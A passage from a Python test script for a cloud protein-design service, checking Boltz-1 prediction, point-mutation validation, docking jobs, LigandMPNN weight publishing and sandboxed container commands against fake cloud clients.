      _asked <= set(re.findall(r"'(--[\w-]+)'", _core_file)),
      str(sorted(_asked - set(re.findall(r"'(--[\w-]+)'", _core_file)))))
check("the classic Dockerfile knows nothing of any of it",
      "boltz" not in _dockerfile_text.lower())
check("a stale Dockerfile.core would stop its build before it starts",
      "DOCKERFILE=Dockerfile.core" in _build_sh and "worker/$DOCKERFILE" in _build_sh)

section("a machine ends itself")
for name in ("poweroff", "alive"):
    Path(CONTROL, name).unlink(missing_ok=True)
with split_box(Docker(have={CORE})) as box:
    asked = []
    box.worker._sudo = lambda *c: asked.append(c)
    box.worker._schedule_poweroff()
    check("the deadline is put off by leaving a file", Path(CONTROL, "alive").exists())
    box.worker._poweroff()
    check("and the machine ended the same way", Path(CONTROL, "poweroff").exists())
    check("without sudo, which that unit cannot use", asked == [])
with Box() as box:
    asked = []
    box.worker._sudo = lambda *c: asked.append(c)
    box.worker._poweroff()
    check("with no helper it is sudo, exactly as it was",
          asked == [("/sbin/shutdown", "-c"), ("/sbin/shutdown", "-h", "now")], str(asked))
shutil.rmtree(CONTROL, ignore_errors=True)

section("Boltz-1 over the hosted API")


class FakeSsm:
    def __init__(self, mode="split", core=CORE):
        self.values = {"/m": mode, "/c": core}

    def get_parameter(self, Name):
        return {"Parameter": {"Value": self.values[Name]}}


BOOT = {"PROTEINCAD_BOOT_PARAMETER": "/m", "PROTEINCAD_CORE_PARAMETER": "/c"}
CHAINS = {"entities": [{"type": "protein", "sequence": "ACDEFGHIKLMNPQRSTVWY"},
                       {"type": "ligand", "ccd": "ATP"}], "settings": {"samples": 20}}


def hosted(**values):
    world = World(**BOOT)
    cloud_api.set_client("ssm", FakeSsm(**values))
    cloud_api._BOOT.update(at=0.0)
    return world


with hosted() as world:
    answer = world.call("POST", "/predict", CHAINS)
    check("a prediction is queued", answer["statusCode"] == 200, str(answer["json"])[:90])
    check("and says back what it understood",
          [c["type"] for c in answer["json"]["chains"]] == ["protein", "ligand"])
    check("its samples held to the same cap as anybody's designs",
          answer["json"]["total"] == 8, str(answer["json"]["total"]))
    check("it waits on the lane a card reads",
          len(world.sqs.messages) == 1)
    catalogue = world.call("GET", "/predict/options", function="api")["json"]
    check("the catalogue says it can run", catalogue["available"] and not catalogue["why"])
    bad = world.call("POST", "/predict", {"entities": [{"type": "protein", "sequence": "B4D"}]})
    check("a bad chain is a 400 that names it", bad["statusCode"] == 400
          and "alphabet" in bad["json"]["error"], bad["json"]["error"])
    both = world.call("POST", "/fold", {"pdb": BACKBONE, "name": "x.pdb", "settings": {
        "folder": "boltz1", "scoreSite": True, "siteResidue": "A-3"}})
    check("Boltz-1 and PLACER in one job is refused with the reason",
          both["statusCode"] == 400 and "different images" in both["json"]["error"],
          str(both["json"])[:80])
    check("and the panel is told a fold needs Boltz-1",
          world.call("GET", "/machine", function="api")["json"]["fold_needs"]
          == ["proteinmpnn", "boltz1"])

for values, needle in (({"mode": "classic"}, "boot-mode.sh split"),
                       ({"core": "REPLACE-ME-WITH-A-DIGEST"}, "build.sh core")):
    with hosted(**values) as world:
        answer = world.call("POST", "/predict", CHAINS)
        check(f"refused before a card is started: {needle}",
              answer["statusCode"] == 409 and needle in answer["json"]["error"]
              and not world.sqs.messages and not world.jobs_in_table())
        check("and a fold still means what it always did",
              world.call("GET", "/machine", function="api")["json"]["fold_needs"]
              == list(cw.FOLD_MODELS))
with World() as world:
    check("a deployment with no switch to read refuses nothing on that account",
          world.call("POST", "/predict", CHAINS)["statusCode"] == 200)

# ----------------------------------------------------------- point mutation

section("a point mutation over the hosted API")
CAM = (ROOT / "tools" / "fixtures" / "calmodulin-1cll.pdb").read_text()
CHANGE = {"chain": "A", "number": 18, "insertion": "", "id": "A", "index": 14,
          "from": "LEU", "to": "TRP"}


def predicted(world, settings, **who):
    return world.call("POST", "/predict", {"pdb": CAM, "name": "cam.pdb", "settings": settings},
                      **who)


def hosted_roomy(**more):
    """The hosted API with room for a dozen jobs, which a pair and their refusals need."""
    world = World(**BOOT, PROTEINCAD_DAILY_JOBS="50", PROTEINCAD_CONCURRENT_JOBS="50",
                 PROTEINCAD_GLOBAL_DAILY_JOBS="50", **more)
    cloud_api.set_client("ssm", FakeSsm())
    cloud_api._BOOT.update(at=0.0)
    return world


with hosted_roomy() as world:
    wild = predicted(world, {"group": "cam-1"})
    mutant = predicted(world, {"group": "cam-1", "mutate": "A:L18W"})
    check("a wild type and a mutant are both queued", wild["statusCode"] == 200
          and mutant["statusCode"] == 200 and len(world.sqs.messages) == 2,
          str(mutant["json"])[:100])
    stored = json.loads(world.s3.objects[("proteincad-data", f"specs/{mutant['json']['id']}.json")])
    check("the spec the worker reads is for the mutant sequence",
          stored["chains"][0]["sequence"][14] == "W"
          and json.loads(world.s3.objects[("proteincad-data", f"specs/{wild['json']['id']}.json")])[
              "chains"][0]["sequence"][14] == "L")
    check("and carries where, and which group", stored["source"] == {
        "file": "cam.pdb", "mutations": [CHANGE], "group": "cam-1"}, str(stored["source"]))
    check("compared with the structure as it was",
          cw.boltz_chains(stored["reference"]["pdb"])["chains"][0]["sequence"][14] == "L")
    check("the reply says what was changed, with the note that it is not an energy",
          mutant["json"]["source"]["mutations"] == [CHANGE]
          and any("A-18 LEU->TRP" in n for n in mutant["json"]["notes"])
          and any("not a stability change" in n for n in mutant["json"]["notes"]))
    rows = {row["job_id"]: row for row in world.jobs_in_table()}
    check("the job record keeps it, through the table's own encoding, insertion code and all",
          rows[mutant["json"]["id"]]["source"] == stored["source"]
          and rows[wild["json"]["id"]]["source"] == {"file": "cam.pdb", "group": "cam-1"},
          str(rows[mutant["json"]["id"]]["source"]))
    listing = world.call("GET", "/jobs", function="api")["json"]["jobs"]
    check("the list is enough to pair them after a reload",
          sorted((j["source"]["group"], bool(j["source"].get("mutations"))) for j in listing)
          == [("cam-1", False), ("cam-1", True)], str([j["source"] for j in listing])[:120])
    check("and so is the job", world.call("GET", f"/jobs/{mutant['json']['id']}",
                                         function="api")["json"]["source"] == stored["source"])
    plain = predicted(world, {})
    check("a job that asks for neither is the job it was",
          plain["json"]["source"] == {"file": "cam.pdb"}, str(plain["json"]["source"]))

    before = (len(world.sqs.messages), len(world.jobs_in_table()), len(world.s3.objects))
    for label, settings, needle in (
            ("a protonation state", {"mutate": "A-18-HIE"}, "HIE"),
            ("a deletion", {"mutate": "A:L18del"}, "deletion"),
            ("the wild type", {"mutate": "L18L"}, "already the wild-type residue"),
            ("the wrong wild type", {"mutate": "A:Val18Trp"}, "A-18 is LEU in this structure"),
            ("a ligand", {"mutate": "A-153-W"}, "not a protein residue"),
            ("a residue that is not there", {"mutate": "A-500-W"}, "is not in this structure"),
            ("one position twice", {"mutate": "L18W L18A"}, "given twice"),
            ("a group that is not a label", {"group": "a b"}, "group is a label"),
            ("an object that is not a mutation", {"mutate": {"18": "W"}}, "chain-number")):
        got = predicted(world, settings)
        check(f"{label} is a 400 with the reason", got["statusCode"] == 400
              and needle in got["json"]["error"], f"{got['statusCode']} {got['json']}"[:140])
    check("and none of them was queued, billed or stored",
          (len(world.sqs.messages), len(world.jobs_in_table()), len(world.s3.objects)) == before)
    got = world.call("POST", "/predict", {"entities": [
        {"type": "protein", "sequence": "ACDEFGHIKL"}], "settings": {"mutate": "A-3-W"}})
    check("typed chains cannot be mutated: a 400", got["statusCode"] == 400
          and "no structure here" in got["json"]["error"], str(got["json"])[:100])

    # A spec somebody wrote by hand reaches the same validator.
    honest = stored
    lie = json.loads(json.dumps(stored))
    lie["source"]["mutations"][0]["from"] = "VAL"
    for label, body, code, needle in (
            ("an honest hand-sent mutant", honest, 200, ""),
            ("one whose provenance says another wild type", lie, 400, "has LEU there"),
            ("one whose sequence was changed where nothing says so",
             {**honest, "chains": [{**honest["chains"][0], "sequence":
                                    honest["chains"][0]["sequence"][:40] + "W"
                                    + honest["chains"][0]["sequence"][41:]}] + honest["chains"][1:]},
             400, "does not say so")):
        got = world.call("POST", "/design", body)
        check(f"{label} through POST /design: {code}", got["statusCode"] == code
              and needle in got["json"].get("error", ""), f"{got['statusCode']} {got['json']}"[:140])

    # A design this deployment made, mutated and predicted again.
    done = predicted(world, {})["json"]["id"]
    world.s3.objects[("proteincad-data", f"results/{done}/design_000.pdb")] = CAM.encode()
    world.dynamo.update_item(
        TableName="proteincad-jobs", Key=cloud_api.job_key(done),
        **cloud_api.set_fields(status="done", progress=1, designs=[
            {"name": "boltz_01", "metrics": {}, "atoms": 1133,
             "key": f"results/{done}/design_000.pdb"}]))
    got = world.call("POST", f"/jobs/{done}/designs/0/predict", {"mutate": "L18W", "group": "g2"})
    check("a design it made can be mutated and predicted again", got["statusCode"] == 200
          and got["json"]["source"] == {"job": done, "design": 0, "name": "boltz_01",
                                        "mutations": [CHANGE], "group": "g2"},
          f"{got['statusCode']} {got['json']}"[:140])
    got = world.call("POST", f"/jobs/{done}/designs/0/predict", {"mutate": "L18L"})
    check("and is refused the same way", got["statusCode"] == 400
          and "already the wild-type" in got["json"]["error"])

with hosted_roomy(PROTEINCAD_OWNERS="owner@example.com") as world:
    got = predicted(world, {"mutate": "L18W", "group": "cam-1"}, user="g", email="g@example.com")
    check("a guest's mutant is shut out as every GPU job is, and nothing is queued",
          got["statusCode"] == 403 and "not open to the public" in got["json"]["error"]
          and not world.sqs.messages and not world.jobs_in_table(),
          f"{got['statusCode']} {got['json']}"[:120])
    got = predicted(world, {"mutate": "L18W", "group": "cam-1"}, **ME)
    check("the owner's is queued", got["statusCode"] == 200
          and got["json"]["source"]["mutations"] == [CHANGE], str(got["json"])[:120])

# ------------------------------------------------------------------- docking

section("docking, hosted")
from proteincad import design                                         # noqa: E402


def _helix(angle=0.0, chain="A", residues=40):
    """A helix off the axis, turned about z: enough to be one of a ring."""
    out, serial = [], 0
    for i in range(residues):
        for atom, (radius, turn, rise) in (("N", (1.46, -28, -0.9)), ("CA", (2.29, 0, 0.0)),
                                           ("C", (1.66, 26, 1.1)), ("O", (2.0, 24, 2.3)),
                                           ("CB", (3.3, -20, -0.5))):
            a = math.radians(100 * i + turn)
            x, y = radius * math.cos(a) + 18, radius * math.sin(a)
            serial += 1
            out.append(cw.pdb_atom(serial, "ATOM", atom, "LEU", chain, i + 1, (
                x * math.cos(angle) - y * math.sin(angle),
                x * math.sin(angle) + y * math.cos(angle), 1.5 * i + rise), element=atom[0]))
    return "\n".join(out)


RING3 = "\n".join(_helix(2 * math.pi * k / 3, "ABC"[k]) for k in range(3)) + "\nEND\n"
DOCK = {"architecture": "AXLE_3", "bodies": [{"pdb": RING3, "name": "axle"},
                                              {"pdb": RING3, "name": "rotor"}],
        "settings": {"keep": 30, "beam": 900_000}}
with World() as world:
    answer = world.call("POST", "/dock", DOCK)
    check("a dock is queued", answer["statusCode"] == 200, str(answer["json"])[:120])
    check("and says which ring it found in each component",
          [c["fold"] for c in answer["json"]["components"]] == [3, 3])
    kept = json.loads(world.s3.objects[("proteincad-data",
                                        world.jobs_in_table()[0]["spec_key"])])
    check("what is kept is capped like anybody's designs, and both its names agree",
          kept["run"]["keep"] == kept["run"]["numDesigns"] == 8, str(kept["run"]["keep"]))
    check("the beam is capped too", kept["run"]["beam"] == 300_000, str(kept["run"]["beam"]))
    check("and the runner is not the caller's to choose", kept["model"] == "ec2")
    before = len(world.jobs_in_table())
    dry = world.call("POST", "/dock/validate", DOCK, function="api")
    check("a check answers and queues nothing", dry["statusCode"] == 200 and dry["json"]["ok"]
          and len(world.jobs_in_table()) == before, str(dry["json"])[:90])
    for body, needle in (
            ({**DOCK, "architecture": "T32"}, "multiple of 2"),
            ({**DOCK, "bodies": DOCK["bodies"][:1]}, "2 components"),
            ({**DOCK, "bodies": [{"pdb": "hello"}, DOCK["bodies"][1]]}, "structure"),
            ({**DOCK, "settings": {"table": "afilmv_ehl"}}, "GB of memory"),
            ({**DOCK, "settings": {"run": 1, "beam": "lots"}}, "not a number"),
            ({"architecture": "AXLE_3"}, "must be a list")):
        bad = world.call("POST", "/dock", body)
        check(f"refused before anything is started: {needle}", bad["statusCode"] == 400
              and needle in bad["json"]["error"], str(bad["json"])[:110])
    other = world.call("POST", "/dock", {**DOCK, "bodies": [
        {"job": answer["json"]["id"], "design": 0}, DOCK["bodies"][1]]}, user="somebody-else")
    check("a design is only its owner's to dock", other["statusCode"] in (403, 404),
          str(other["json"])[:90])
    catalogue = world.call("GET", "/dock/options", function="api")["json"]
    check("the catalogue offers the tables there is a machine for",
          sorted(catalogue["tables"]) == ["ailv_h", "ilv_h"] and catalogue["available"])
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told which weights each table is",
          view["dock_needs"] == cw.RPXDOCK_MODELS and not view["dock_why"])

with World() as world:
    world.machine_is("ready", instance_id="i-1", build=cloud_api.code_version(),
                     image_build="0123456789ab", image_tools="placer,boltz1")
    answer = world.call("POST", "/dock", DOCK)
    check("a machine whose image has no RPXDock refuses with the command that builds one",
          answer["statusCode"] == 409 and "build.sh core" in answer["json"]["error"],
          str(answer["json"])[:90])
    world.machine_is("ready", instance_id="i-1", build=cloud_api.code_version(),
                     image_build="0123456789ab", image_tools="placer,rpxdock")
    check("and one that has it does not",
          world.call("POST", "/dock", DOCK)["statusCode"] == 200)

DOCK_SPEC = design.validate_spec(design.build_dock_spec("C3", [{"pdb": _helix() + "\nEND\n",
                                                                "name": "m"}], {"keep": 2}))
for which, make in (("classic", Box), ("core", lambda: split_box(Docker(have=[CORE])))):
    with make() as box:
        seen = []
        real = box.worker._run_container

        def watch(command, job_id, timeout):
            seen.append(list(command))
            return real(command, job_id, timeout)
        box.worker._run_container = watch
        run_spec(box, DOCK_SPEC)
        command = " ".join(seen[-1]) if seen else ""
        check(f"a dock on the {which} image is given its tables, read only",
              ":/models/rpxdock/ilv_h:ro" in command and ":/models/rpxdock/ailv_h:ro" in command)
        check("  where the program is told to look",
              "PROTEINCAD_RPXDOCK_TABLES=/models/rpxdock" in command)
        check("  in a cage with everything the other jobs' has",
              all(flag in command for flag in ("--network none", "--read-only", "--cap-drop ALL")))
        check("  and only the table it uses is fetched",
              any("rpxdock_ilv_h" in d for d in box.downloads)
              and not any("rpxdock_ailv_h" in d or "esmfold" in d for d in box.downloads),
              str(box.downloads)[:80])
        run_spec(box, FOLD)
        check("a job that is not a dock has none of it",
              "rpxdock" not in " ".join(seen[-1]) if seen else False)
with Box() as box:
    box.worker.tools = ["placer"]
    done = run_spec(box, DOCK_SPEC)
    check("a worker whose image said it has no RPXDock fails the job rather than trying",
          done["status"] == "failed" and "build.sh image" in done["error"], done["error"])

# ------------------------------------------------------------------ LigandMPNN

section("LigandMPNN, hosted")


def with_ligand(pdb=BACKBONE):
    """A backbone with a haem beside it, which is what makes LigandMPNN worth
    asking for: ProteinMPNN is given the backbone and does not see the haem."""
    return pdb.replace("END\n", "") + (
        "HETATM%5d  FE  HEM B%4d    %8.3f%8.3f%8.3f  1.00  0.00          FE\nEND\n"
        % (31, 100, 5.0, 3.0, 0.0))


def fold_of(pdb, **run):
    return {**FOLD, "complex": {"pdb": pdb, "binderChains": ["A"]},
            "run": {"numDesigns": 1, **run}}


NAMED = fold_of(with_ligand(), sequencer="ligandmpnn")
AUTO_LIGAND = fold_of(with_ligand())
AUTO_PLAIN = fold_of(BACKBONE)

check("a named LigandMPNN fetches its own weights in place of ProteinMPNN's",
      cw.models_for(NAMED) == ["ligandmpnn", "esmfold"]
      and cw.models_for(fold_of(with_ligand(), sequencer="ligandmpnn", folder="boltz1"))
      == ["ligandmpnn", "boltz1"], str(cw.models_for(NAMED)))
check("and one that did not name it fetches what it always did, ligand or no ligand",
      cw.models_for(AUTO_LIGAND) == cw.models_for(AUTO_PLAIN) == ["proteinmpnn", "esmfold"])
check("it is in either image, since it needs no environment of its own",
      cw.pack_for(NAMED) == "classic"
      and cw.pack_for(fold_of(with_ligand(), sequencer="ligandmpnn", folder="boltz1")) == "core")
check("it is a model the panel can draw, with a size", cw.MODELS_BY_ID["ligandmpnn"]["bytes"] > 0)
check("and the stages that are not stage two never ask for it",
      all("ligandmpnn" not in cw.models_for(s) for s in (
          {"kind": "predict"}, {"kind": "placer"}, {"kind": "dock"}, {"kind": "binder"})))


def watched(box, body):
    """One job, with the command the container was started with and the spec it
    was handed read at the moment docker would have been invoked."""
    seen: dict = {"command": [], "spec": {}}
    real = box.worker._run_container

    def watch(command, job_id, timeout):
        seen["command"] = list(command)
        seen["spec"] = json.loads((Path(command[command.index("-v") + 1].split(":")[0])
                                   / "spec.json").read_text())
        return real(command, job_id, timeout)
    box.worker._run_container = watch
    done = run_spec(box, body)
    return done, " ".join(seen["command"]), seen["spec"].get("run") or {}


def unpublished(box, model="ligandmpnn"):
    """The bucket as it is on a deployment that never published `model`."""
    key = ("proteincad-data", "weights/manifest.json")
    manifest = json.loads(box.s3.objects[key])
    manifest["models"].pop(model)
    box.s3.objects[key] = json.dumps(manifest).encode()
    box.worker._manifest = None


for which, make in (("classic", Box), ("core", lambda: split_box(Docker(have=[CORE])))):
    with make() as box:
        done, command, run = watched(box, NAMED)
        check(f"a named LigandMPNN runs on the {which} image", done["status"] == "done",
              done["error"])
        check("  with its checkpoints mounted read only where it looks",
              ":/models/ligandmpnn:ro" in command, command[-200:])
        check("  and told which interpreter and which folder",
              "PROTEINCAD_LIGANDMPNN_PYTHON=/opt/rfd3/bin/python" in command
              and "PROTEINCAD_LIGANDMPNN_WEIGHTS=/models/ligandmpnn" in command)
        check("  in the same cage as every other job",
              all(flag in command for flag in ("--network none", "--read-only", "--cap-drop ALL",
                                                "--cap-drop ALL")))
        check("  before the image, which is still the last two arguments",
              command.split()[-1] == "/work/spec.json"
              and command.index("ligandmpnn") < command.index(
                  box.worker.core_image if which == "core" else box.worker.image))
        check("  and only its own weights are fetched",
              any("ligandmpnn" in d for d in box.downloads)
              and not any("proteinmpnn" in d for d in box.downloads), str(box.downloads)[:90])
        check("  and the spec it is handed says so", run.get("sequencer") == "ligandmpnn")

        done, command, run = watched(box, AUTO_PLAIN)
        check(f"a fold that names nothing, on {which}, has none of it",
              done["status"] == "done" and "ligandmpnn" not in command
              and "sequencer" not in run, done["error"])

        done, command, run = watched(box, AUTO_LIGAND)
        check("a fold with a ligand in it and no choice made is settled on LigandMPNN here, "
              "which published it",
              done["status"] == "done" and run.get("sequencer") == "ligandmpnn"
              and ":/models/ligandmpnn:ro" in command, str(run))

with Box() as box:
    for command in (box.worker.container_command("j1", Path("/w/j1")),
                    box.worker.core_command("j1", Path("/w/j1"))):
        check("neither base command carries it, so no other job's container changes",
              "ligandmpnn" not in " ".join(command))
    done, command, run = watched(box, DOCK_SPEC)
    check("and a dock gets its tables and nothing of this",
          "rpxdock" in command and "ligandmpnn" not in command, done["error"])

with Box() as box:
    unpublished(box)
    done, command, run = watched(box, AUTO_LIGAND)
    check("a deployment that never published its weights keeps ProteinMPNN for a ligand",
          done["status"] == "done" and "sequencer" not in run and "ligandmpnn" not in command
          and any("proteinmpnn" in d for d in box.downloads), str(run))
    done, command, run = watched(box, NAMED)
    check("and a job that names it is told by name which weights are not there",
          done["status"] == "failed" and "ligandmpnn" in done["error"], done["error"][:110])

# 1 December 2026, the first hosted attempt. Bob named `ligandmpnn` three times and each
# job came back "could not fetch ligandmpnn from the weights bucket. The machine record
# says why." -- which sent it to `gpu_status` to find the reason -- with a
# `worker_mismatch` that said to rebuild the image, which the job never reached and which
# would not have helped. These pin the three things that made a missing upload cost an
# afternoon: the reason is in the job, the job does not blame the image, and publishing
# the weights is enough without replacing the machine.
with Box() as box:
    unpublished(box)
    done = run_spec(box, NAMED)
    said = cloud_api.job_to_dict(done)
    check("a job whose weights were never published says which, and why, in its own error",
          done["status"] == "failed" and "could not fetch ligandmpnn" in done["error"]
          and "weights manifest has no 'ligandmpnn'" in done["error"], done["error"][:160])
    check("  and the command that publishes them, by the name this build.sh takes",
          "build.sh weights ligandmpnn" in done["error"], done["error"][-200:])
    check("  not a pointer to a record somebody has to go and read",
          "machine record" not in done["error"])
    check("  and the container was never started for it", not box.container_calls)
    check("a job that never reached a container names the code that turned it away",
          done.get("worker") == cw.code_version(), str(done.get("worker")))
    check("  so the API does not tell it to rebuild an image it never ran in",
          "worker_mismatch" not in said, str(said.get("worker_mismatch", ""))[:100])
    check("  while a finished job that really reports no build still does, as before",
          "worker_mismatch" in cloud_api.job_to_dict({"status": "failed", "worker": ""}))

    # The same machine, the bucket published to while it was up.
    key = ("proteincad-data", "weights/manifest.json")
    published = json.dumps(weights_manifest()).encode()
    held = box.s3.objects[key]
    box.s3.objects[key] = published
    done = run_spec(box, NAMED)
    check("a machine that read the manifest without it does not look again within half a minute",
          done["status"] == "failed" and "manifest has no" in done["error"], done["error"][:90])
    box.clock += sqs_worker.MANIFEST_RECHECK + 1
    done = run_spec(box, NAMED)
    check("but publishing while it is up is enough: it asks again, and the job runs",
          done["status"] == "done", done["error"][:160])
    check("  without the machine being replaced or its manifest reset by hand",
          box.worker.manifest_entry("ligandmpnn") is not None)
    box.s3.objects[key] = held

with Box() as box:
    box.worker.tools = ["placer", "boltz1"]
    done, command, run = watched(box, AUTO_LIGAND)
    check("an image that said it cannot run LigandMPNN is not sent a ligand job on `auto`",
          done["status"] == "done" and "sequencer" not in run and "ligandmpnn" not in command,
          done["error"])
    before = len(box.container_calls)
    done = run_spec(box, NAMED)
    check("and one that names it fails the job with the command that builds one, unrun",
          done["status"] == "failed" and "build.sh image" in done["error"]
          and "ProteinMPNN" in done["error"] and len(box.container_calls) == before,
          done["error"][:120])
    box.worker.tools = ["none"]
    check("an image too old to say what it holds is the same answer",
          run_spec(box, NAMED)["status"] == "failed")

# A fresh box, because a guest is allowed three jobs a day and that is the allowance
# being spent rather than anything this is about.
with Box() as box:
    box.worker.tools = ["placer", "ligandmpnn"]
    done, command, run = watched(box, AUTO_LIGAND)
    check("and one that says it has it settles a ligand job on it",
          done["status"] == "done" and run.get("sequencer") == "ligandmpnn", done["error"])
    box.worker.tools = []
    done, command, run = watched(box, AUTO_LIGAND)
    check("a machine that has not said what it holds is not held to it",
          done["status"] == "done" and run.get("sequencer") == "ligandmpnn", str(run))

with split_box(Docker(have=[CORE])) as box:
    box.worker.tools = ["placer"]
    before = len(box.container_calls)
    done = run_spec(box, NAMED)
    check("in split mode the sentence names the small image's build",
          done["status"] == "failed" and "build.sh core" in done["error"]
          and len(box.container_calls) == before, done["error"][:120])

# The API: refused before a card is started, on the machine's own say-so.
LM_BODY = {"pdb": with_ligand(), "name": "site.pdb", "chains": ["A"]}
with World() as world:
    world.machine_is("ready", instance_id="i-1", build=cloud_api.code_version(),
                     image_build="0123456789ab", image_tools="placer,boltz1")
    named = world.call("POST", "/fold", {**LM_BODY, "settings": {"sequencer": "ligandmpnn"}})
    check("a machine whose image cannot run LigandMPNN refuses a job that names it, with the "
          "command that builds one",
          named["statusCode"] == 409 and "build.sh core" in named["json"]["error"]
          and "ProteinMPNN" in named["json"]["error"], str(named["json"])[:100])
    check("and queued nothing", not world.jobs_in_table())
    auto = world.call("POST", "/fold", {**LM_BODY, "settings": {}})
    check("while one that left it open is accepted, and settled where the machine knows",
          auto["statusCode"] == 200, str(auto["json"])[:100])
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told why, and which weights each designer is",
          "build.sh" in view["ligandmpnn_why"]
          and view["sequencer_needs"] == {
              "proteinmpnn": ["proteinmpnn"],
              "ligandmpnn": ["ligandmpnn"],
              # Two, because a DynamicMPNN design has no score of its own and
              # ProteinMPNN is what scores it against each state.
              "dynamicmpnn": ["dynamicmpnn", "proteinmpnn"]}, str(view)[:60])
    check("and the model is one the machine can be asked to download",
          "ligandmpnn" in view["known"]
          and "ligandmpnn" in [m["id"] for m in view["models"]])
    world.machine_is("ready", instance_id="i-1", build=cloud_api.code_version(),
                     image_build="0123456789ab", image_tools="placer,ligandmpnn")
    again = world.call("POST", "/fold", {**LM_BODY, "settings": {
        "sequencer": "ligandmpnn", "noise": 0.2, "sideChains": True}})
    check("one whose image can run it takes the job", again["statusCode"] == 200,
          str(again["json"])[:100])
    kept = json.loads(world.s3.objects[("proteincad-data", world.jobs_in_table()[-1]["spec_key"])])
    check("and what it settled on is in the spec that was kept",
          kept["run"]["sequencer"] == "ligandmpnn" and kept["run"]["noise"] == 0.2
          and kept["run"]["sideChains"] is True, str(kept["run"]))
    check("the panel is told nothing is wrong",
          world.call("GET", "/machine", function="api")["json"]["ligandmpnn_why"] == "")
    for settings, needle in (({"sequencer": "proteinmpnn", "noise": 0.1}, "settings of LigandMPNN"),
                             ({"noise": 0.7}, "not one of them"),
                             ({"sequencer": "nonsense"}, "is not")):
        bad = world.call("POST", "/fold", {**LM_BODY, "settings": settings})
        check(f"a setting that cannot mean anything is a 400: {needle}",
              bad["statusCode"] == 400 and needle in bad["json"]["error"], str(bad["json"])[:100])
with World() as world:
    check("a deployment with no machine up refuses nothing on that account",
          world.call("POST", "/fold", {**LM_BODY, "settings": {"sequencer": "ligandmpnn"}}
                     )["statusCode"] == 200)

# --------------------------------------------------------------------------
# `absent` was two things. The worker says what the bucket holds, and the API
# turns that into a word for each model and a verdict for LigandMPNN.
#
# A model with no record on this machine reads `absent` both when nobody has
# published its weights (a job that needs it fails, and there is a command to
# run) and when nobody has asked for them yet (they are fetched on first use;
# nothing to do). An agent reading the one word spent a campaign on the
# difference. The Lambda cannot read weights/ -- on purpose -- so only the
# machine can say which it is, and it says it on its own record.
print("\nthe weights bucket, said by the machine that can read it")

with Box() as box:
    box.worker.announce(cloud_api.READY)
    said = box.machine_record().get("published", "")
    check("a machine that can read the manifest says which models it lists",
          "ligandmpnn" in said.split(",") and "rfdiffusion" in said.split(","), said)
    check("  and only the models this build knows, in an order that does not change",
          said == ",".join(sorted(set(said.split(","))))
          and set(said.split(",")) <= set(cw.MODELS_BY_ID), said)

    unpublished(box)
    box.clock += sqs_worker.MANIFEST_RECHECK + 1
    box.worker.announce(cloud_api.READY)
    said = box.machine_record().get("published", "")
    check("one whose bucket lacks LigandMPNN says so, and still lists the others",
          "ligandmpnn" not in said.split(",") and "rfdiffusion" in said.split(","), said)

    reads = [0]
    real = box.worker.manifest

    def counted(again=False):
        reads[0] += 1
        return real(again)

    box.worker.manifest = counted
    for _ in range(5):
        box.worker.announce(cloud_api.READY)
    check("and does not read the bucket on every beat of an idle loop",
          reads[0] <= 5 and box.worker._manifest is not None, str(reads[0]))
    reads[0] = 0
    box.worker.manifest = real
    box.s3.objects[("proteincad-data", "weights/manifest.json")] = json.dumps(
        weights_manifest()).encode()
    box.worker.announce(cloud_api.READY)
    check("it does not look again within half a minute either",
          "ligandmpnn" not in box.machine_record().get("published", "").split(","))
    box.clock += sqs_worker.MANIFEST_RECHECK + 1
    box.worker.announce(cloud_api.READY)
    check("but once it is published it says so, without the machine being replaced",
          "ligandmpnn" in box.machine_record().get("published", "").split(","),
          box.machine_record().get("published", ""))

with Box() as box:
    del box.s3.objects[("proteincad-data", "weights/manifest.json")]
    box.worker._manifest = None
    before = box.machine_record().get("published")
    box.worker.announce(cloud_api.READY)
    box.worker.announce(cloud_api.READY)
    check("a machine that cannot read the bucket says nothing, not that it is empty",
          box.machine_record().get("published") == before
          and box.worker.published_names() is None, str(box.machine_record().get("published")))
    box.s3.objects[("proteincad-data", "weights/manifest.json")] = json.dumps(
        {"models": {}}).encode()
    box.worker._published_error = ""
    box.worker._manifest = None
    box.worker.announce(cloud_api.READY)
    check("and one whose bucket has nothing in it says `none`, which is a different thing",
          box.machine_record().get("published") == "none",
          str(box.machine_record().get("published")))

IMAGE_OK = "placer,boltz1,ligandmpnn"
with World() as world:
    def view_of(**fields):
        world.machine_is("ready", instance_id="i-1", build=cloud_api.code_version(),
                         image_build="0123456789ab", **fields)
        view = world.call("GET", "/machine", function="api")["json"]
        return {m["id"]: m for m in view["models"]}, view["ligandmpnn_status"]

    models, status = view_of(image_tools=IMAGE_OK, published="ligandmpnn,rfdiffusion")
    check("published and not fetched is `published`, with the reason absent is not a fault",
          models["ligandmpnn"]["state"] == "absent"
          and models["ligandmpnn"]["availability"] == "published"
          and "not a fault" in models["ligandmpnn"]["note"], str(models["ligandmpnn"]))
    check("the same word that was ambiguous is still there, for the panel that draws it",
          models["rfdiffusion"]["state"] == "absent")
    check("LigandMPNN in that state is `not_yet_used`, and says nothing needs doing",
          status["state"] == "not_yet_used" and "fetched" in status["why"], str(status))

    models, status = view_of(image_tools=IMAGE_OK, published="rfdiffusion")
    check("absent and unpublished is `not_published`, with the command that fixes it",
          models["ligandmpnn"]["state"] == "absent"
          and models["ligandmpnn"]["availability"] == "not_published"
          and "build.sh weights ligandmpnn" in models["ligandmpnn"]["note"],
          str(models["ligandmpnn"]))
    check("LigandMPNN says so too, and it is not confused with the previous state",
          status["state"] == "not_published" and "build.sh weights ligandmpnn" in status["why"],
          str(status))

    # `machine_is` merges into the record that is there, so "has not said" has to be
    # planted as an empty value rather than left out.
    models, status = view_of(image_tools=IMAGE_OK, published="")
    check("a machine that has not said what is published is `unknown`, not a guess either way",
          models["ligandmpnn"]["availability"] == "unknown" and status["state"] == "unknown"
          and "has not said" in models["ligandmpnn"]["note"], str(status))

    models, status = view_of(image_tools="placer,boltz1", published="ligandmpnn")
    check("an image that predates LigandMPNN is `image_cannot`, whatever the bucket holds",
          status["state"] == "image_cannot" and "build.sh core" in status["why"], str(status))

    world.model_is("ligandmpnn", "ready", instance_id="i-1")
    models, status = view_of(image_tools=IMAGE_OK, published="ligandmpnn")
    check("weights on this machine's disk, and an image that can read them, is `ready`",
          models["ligandmpnn"]["availability"] == "ready" and status["state"] == "ready",
          str(status))
    world.model_is("ligandmpnn", "ready", instance_id="i-1")
    models, status = view_of(image_tools="placer", published="ligandmpnn")
    check("but weights on a disk with no code to read them are not a LigandMPNN",
